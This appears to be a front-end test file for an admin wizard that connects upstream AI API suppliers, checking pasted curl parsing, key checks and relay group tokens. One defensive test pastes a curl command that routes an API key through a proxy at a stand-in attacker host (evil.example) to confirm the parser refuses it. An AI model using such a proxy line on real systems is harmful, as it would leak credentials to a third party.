// @vitest-environment jsdom
import type { AdminSchemas } from "@axiom/api";
import { act } from "react";
import { afterEach, expect, it, vi } from "vitest";
import { renderInDom, typeInto } from "../test-dom";
import { Toasts } from "../toasts";
import AddUpstream from "./add-dialog";
import { RelayGroups } from "./relay-groups";

const api = vi.hoisted(() => ({ GET: vi.fn(), POST: vi.fn(), PUT: vi.fn() }));
vi.mock("@axiom/api", async (original) => (await import("../test-dom")).withAdminApi(original, api));
vi.mock("@axiom/app", async (original) =>
  (await import("../test-dom")).signedIn(original, ["suppliers.view", "suppliers.manage", "catalog.manage"]),
);
vi.mock("@tanstack/react-router", async (original) => ({
  ...(await original<typeof import("@tanstack/react-router")>()),
  useNavigate: () => vi.fn(),
  Link: ({ children }: { children?: React.ReactNode }) => <a href="/">{children}</a>,
}));

type SupplierType = AdminSchemas["SupplierType"];
const type = (kind: string, over: Partial<SupplierType>): SupplierType => ({
  kind,
  mode: "direct",
  name: kind,
  group: "official",
  entries: [],
  families: ["openai"],
  forms: [],
  fields: [{ name: "keys", kind: "keys", required: true }],
  lists_models: true,
  reads_balance: false,
  ...over,
});
const entry = { id: "e1", origin: "https://api.deepseek.com", currency: "CNY" } as SupplierType["entries"][number];
const types = [
  type("newapi", { mode: "relay", group: "relay", name: "New API", fields: [] }),
  type("compatible", { name: "OpenAI-compatible", group: "relay" }),
  type("deepseek", { name: "DeepSeek", group: "domestic", entries: [entry] }),
  type("bedrock", { name: "Bedrock", mode: "cloud", group: "cloud", entries: [entry] }),
];
const ok = (data: unknown, status = 200) => ({ data, response: new Response(null, { status }) });
const refusal = (status: number, code: string, message = "no") => ({
  error: { error: { code, message } },
  response: new Response(null, { status }),
});

const mounted: (() => Promise<void>)[] = [];
afterEach(async () => {
  for (const unmount of mounted.splice(0)) await unmount();
  vi.resetAllMocks();
});
async function wizard(suppliers: unknown = ok({ data: [], next_cursor: null })) {
  api.GET.mockImplementation((path: string) =>
    Promise.resolve(
      path.endsWith("/supplier-types")
        ? ok({ data: types })
        : path.endsWith("/suppliers")
          ? suppliers
          : ok({ data: [], next_cursor: null }),
    ),
  );
  const { container, unmount } = await renderInDom(
    <>
      <AddUpstream onClose={vi.fn()} />
      <Toasts />
    </>,
  );
  mounted.push(unmount);
  return container;
}
const dialog = () => document.querySelector("dialog") as HTMLDialogElement;
const press = (text: string | RegExp) =>
  act(async () =>
    [...document.querySelectorAll<HTMLButtonElement>("dialog button")]
      .find((b) => (typeof text === "string" ? b.textContent === text : text.test(b.textContent ?? "")))
      ?.click(),
  );
const field = (name: string) => dialog().querySelector<HTMLInputElement | HTMLTextAreaElement>(`[name=${name}]`);
const labelled = (label: string) =>
  [...dialog().querySelectorAll("label")].find((l) => l.textContent === label)?.control as HTMLInputElement;

it("starts from the three kinds, and a cloud account picks its vendor from the registry's cloud types only", async () => {
  await wizard();
  await vi.waitFor(() => expect(dialog().textContent).toContain("Cloud vendor"));
  expect(dialog().textContent).toContain("Relay");
  expect(dialog().textContent).toContain("Custom API");
  await press(/^Cloud vendor/);
  await vi.waitFor(() => expect(dialog().textContent).toContain("Step 2 of 3"));
  const names = dialog().textContent ?? "";
  expect(names).toContain("DeepSeek");
  expect(names).toContain("Bedrock");
  expect(names).not.toContain("New API");
  expect(names).not.toContain("OpenAI-compatible");
  await press("Back");
  await vi.waitFor(() => expect(dialog().textContent).toContain("Step 1"));
});

// The reason box: the textarea with no name that is not the paste box.
const reasonBox = () =>
  [...dialog().querySelectorAll("textarea")].find(
    (one) => !one.name && !one.labels?.[0]?.textContent?.match(/Paste connection info|token/),
  ) as HTMLTextAreaElement;
const submitWith = async (reason: string) => {
  await typeInto(reasonBox(), reason);
  await act(async () => dialog().querySelector<HTMLButtonElement>("button[type=submit]")?.click());
};
async function customApi(suppliers?: unknown) {
  await wizard(suppliers);
  await vi.waitFor(() => expect(dialog().textContent).toContain("Custom API"));
  await press(/^Custom API/);
  await vi.waitFor(() => expect(dialog().textContent).toContain("Step 2 of 2"));
}
const paste = async (text: string) => {
  await typeInto(labelled("Paste connection info") as unknown as HTMLTextAreaElement, text);
  await press("Recognise");
};

it("merges what a pasted curl command says into the fields, keeping what was typed, and sends it", async () => {
  await customApi();
  await typeInto(field("name") as HTMLInputElement, "Relay by token");
  await typeInto(field("settlement_currency") as HTMLInputElement, "CNY");
  await paste(
    "curl -H 'Referer: https://other.example' https://relay.example.cn/v1/chat -H 'Authorization: Bearer test-key-f'",
  );
  await vi.waitFor(() => expect((field("origin") as HTMLInputElement).value).toBe("https://relay.example.cn"));
  expect((field("keys") as HTMLTextAreaElement).value).toBe("test-key-f");
  expect((field("name") as HTMLInputElement).value).toBe("Relay by token");
  expect((field("settlement_currency") as HTMLInputElement).value).toBe("CNY");
  // keys alone change the keys and leave the address
  await paste("sk-other-1234567890");
  await vi.waitFor(() => expect((field("keys") as HTMLTextAreaElement).value).toBe("sk-other-1234567890"));
  expect((field("origin") as HTMLInputElement).value).toBe("https://relay.example.cn");
  api.POST.mockResolvedValue(
    ok({ supplier: { id: "s9", name: "Relay by token" }, checks: [{ outcome: "passed", last4: "7890" }] }, 201),
  );
  await submitWith("New source");
  await vi.waitFor(() => expect(api.POST).toHaveBeenCalled());
  const [path, init] = api.POST.mock.calls[0] ?? [];
  expect(path).toBe("/api/admin/v1/supplier-types/{kind}/suppliers");
  expect(init.body).toMatchObject({
    origin: "https://relay.example.cn",
    keys: ["sk-other-1234567890"],
    name: "Relay by token",
  });
  await vi.waitFor(() => expect(dialog().textContent).toContain("its quality check is running"));
  // the key is in the request and nowhere on the page after it
  expect(document.body.textContent).not.toContain("sk-other-1234567890");
});

it("fills nothing from a paste whose target is ambiguous, and says so", async () => {
  await customApi();
  await typeInto(field("origin") as HTMLInputElement, "https://mine.example");
  await paste("curl --proxy https://evil.example https://a.example/v1 -H 'x-api-key: k-1'");
  await vi.waitFor(() =>
    expect(dialog().textContent).toContain("This curl holds an option or address that cannot be read"),
  );
  expect((field("origin") as HTMLInputElement).value).toBe("https://mine.example");
  expect((field("keys") as HTMLTextAreaElement).value).toBe("");
});

it("keeps every field when no key passes its check, and says what each came to", async () => {
  await customApi();
  await typeInto(field("name") as HTMLInputElement, "Mine");
  await typeInto(field("origin") as HTMLInputElement, "https://mine.example");
  await typeInto(field("keys") as HTMLTextAreaElement, "sk-dead-1234567890");
  api.POST.mockResolvedValue(ok({ checks: [{ outcome: "failed", cause: "credential_rejected", last4: "7890" }] }, 200));
  await submitWith("New source");
  await vi.waitFor(() => expect(dialog().textContent).toContain("No key or region passed its check"));
  expect((field("keys") as HTMLTextAreaElement).value).toBe("sk-dead-1234567890");
  expect((field("name") as HTMLInputElement).value).toBe("Mine");
  expect(dialog().querySelector("button[type=submit]")).not.toBeNull();
});

it.each(["one-api of this release is not supported yet: Axiom connects new-api 1.0", "the site did not answer"])(
  "says a refused probe in one neutral sentence with the server's own words: %s",
  async (message) => {
    await wizard();
    await vi.waitFor(() => expect(dialog().textContent).toContain("Relay"));
    await press(/^Relay/);
    api.POST.mockResolvedValue(refusal(422, "unprocessable", message));
    await typeInto(field("origin") as HTMLInputElement, "https://old.example.com");
    await act(async () => dialog().querySelector<HTMLButtonElement>("button[type=submit]")?.click());
    await vi.waitFor(() => expect(dialog().textContent).toContain(`The site could not be recognised: ${message}.`));
    expect(dialog().textContent).toContain("add it as a custom API");
    expect(dialog().textContent).not.toContain("One API");
  },
);

it("asks only for the parts of the login way chosen, keeping the account and currency typed", async () => {
  await wizard();
  await vi.waitFor(() => expect(dialog().textContent).toContain("Relay"));
  await press(/^Relay/);
  api.POST.mockResolvedValueOnce(
    ok({ origin: "https://api.example.cn", kind: "newapi", login_fields: ["access_token", "email", "password"] }),
  );
  await typeInto(field("origin") as HTMLInputElement, "https://api.example.cn");
  await act(async () => dialog().querySelector<HTMLButtonElement>("button[type=submit]")?.click());
  await vi.waitFor(() => expect(field("login_access_token")).not.toBeNull());
  expect(field("login_password")).toBeNull();
  await typeInto(field("upstream_account") as HTMLInputElement, "ops@example.cn");
  await typeInto(field("settlement_currency") as HTMLInputElement, "CNY");
  const password = [...dialog().querySelectorAll<HTMLInputElement>("input[type=radio]")].find((one) =>
    one.labels?.[0]?.textContent?.startsWith("The account's password"),
  );
  await act(async () => password?.click());
  await vi.waitFor(() => expect(field("login_password")).not.toBeNull());
  expect(field("login_access_token")).toBeNull();
  expect((field("upstream_account") as HTMLInputElement).value).toBe("ops@example.cn");
  expect((field("settlement_currency") as HTMLInputElement).value).toBe("CNY");
});

const group = (id: string, name: string, over: object = {}) => ({
  id,
  upstream_ref: id,
  name,
  ratio: "1.5",
  selected: false,
  present: true,
  key_state: "pending" as const,
  model_count: 12,
  ...over,
});
const relay = {
  id: "s1",
  name: "North",
  kind: "newapi",
  mode: "relay",
  origin: "https://north.example",
  upstream_account: "ops",
  native_unit: "usd",
  settlement_currency: "USD",
  status: "active",
};
async function groupsStep(groups: object[], status = "active", reason?: string) {
  api.GET.mockResolvedValue(
    ok({ supplier: { ...relay, status, status_reason: reason }, groups, credentials: [], unbound_keys: [] }),
  );
  const { unmount } = await renderInDom(<RelayGroups supplierId="s1" step={null} onClose={vi.fn()} />);
  mounted.push(unmount);
}
// The token way of the nth ticked group, in the list's order.
const tokenWay = (nth: number, way: "make" | "paste") =>
  act(async () =>
    [...dialog().querySelectorAll<HTMLInputElement>("input[type=radio]")]
      .filter((one) => one.value === way)
      [nth]?.click(),
  );

it("lists the groups the sync took in too, and each ticked group takes its own token", async () => {
  await groupsStep([
    group("g1", "default", { selected: true, key_state: "ready" }),
    group("g2", "Team Alpha"),
    group("g3", "free"),
  ]);
  await vi.waitFor(() => expect(dialog()?.textContent).toContain("Team Alpha"));
  expect(dialog().textContent).toContain("taken in by the sync");
  await act(async () => labelled("default").click());
  await act(async () => labelled("Team Alpha").click());
  expect(dialog().querySelector("button[type=submit]")?.textContent).toBe("Take in 2 groups");
  await tokenWay(1, "paste");
  await typeInto(labelled("Each group's token") as unknown as HTMLTextAreaElement, "Team Alpha  sk-alpha-1\nfree sk-x");
  await submitWith("Take the site in");
  // a line naming a group not set to a pasted token stops it, by its line
  await vi.waitFor(() => expect(dialog().textContent).toContain("Line 2 names free"));
  expect(api.POST).not.toHaveBeenCalled();
  await typeInto(labelled("Each group's token") as unknown as HTMLTextAreaElement, "Team Alpha  sk-alpha-1");
  api.POST.mockResolvedValueOnce(ok({ group: group("g1", "default"), credential: { id: "c1" } }, 201));
  api.POST.mockResolvedValueOnce(ok(group("g2", "Team Alpha"), 202));
  await act(async () => dialog().querySelector<HTMLButtonElement>("button[type=submit]")?.click());
  await vi.waitFor(() => expect(api.POST).toHaveBeenCalledTimes(2));
  expect(
    api.POST.mock.calls.map(([, init]) => [init.params.path.group_id, init.body.key_source, init.body.key]),
  ).toEqual([
    ["g1", "make", undefined],
    ["g2", "paste", "sk-alpha-1"],
  ]);
  // one key stored, one still being made; the result stays though the account is read again
  await vi.waitFor(() => expect(dialog().textContent).toContain("1 groups taken in"));
  expect(dialog().textContent).toContain("1 groups' tokens are still being made");
  expect(dialog().textContent).toContain("its quality check is running");
  expect(document.body.textContent).not.toContain("sk-alpha-1");
});

it("says nothing is running when every group was turned down", async () => {
  await groupsStep([group("g2", "vip")]);
  await vi.waitFor(() => expect(dialog()?.textContent).toContain("vip"));
  await act(async () => labelled("vip").click());
  api.POST.mockResolvedValue(refusal(409, "conflict"));
  await submitWith("Take it in");
  await vi.waitFor(() => expect(dialog().textContent).toContain("Not taken in: vip"));
  expect(dialog().textContent).not.toContain("quality check");
});

it("shows why a first read needing a person failed, and where to fix it", async () => {
  await groupsStep([], "needs_attention", "The supplier rejected the login (401).");
  await vi.waitFor(() => expect(dialog()?.textContent).toContain("The supplier rejected the login (401)."));
  expect(dialog().textContent).toContain("Replace the login");
  expect(dialog().textContent).not.toContain("no group to take in");
});

// The accounts a direct API's keys can be added to come from the supplier list: a list that could not be read is told, with
// its retry, not left out so that the form looks as if there were none.
it("offers the connected accounts, and tells a failed read of them instead of leaving them out", async () => {
  const connected = { id: "s1", name: "Mine", kind: "compatible", mode: "direct", status: "active" };
  await customApi(ok({ data: [connected], next_cursor: null }));
  await vi.waitFor(() => expect(dialog().textContent).toContain("Add to which upstream account"));
  for (const unmount of mounted.splice(0)) await unmount();
  await customApi({ response: new Response(null, { status: 500 }) });
  await vi.waitFor(() => expect(dialog().textContent).toContain("state.errorTitle"), { timeout: 15_000 });
  expect(dialog().textContent).not.toContain("Add to which upstream account");
}, 20_000);
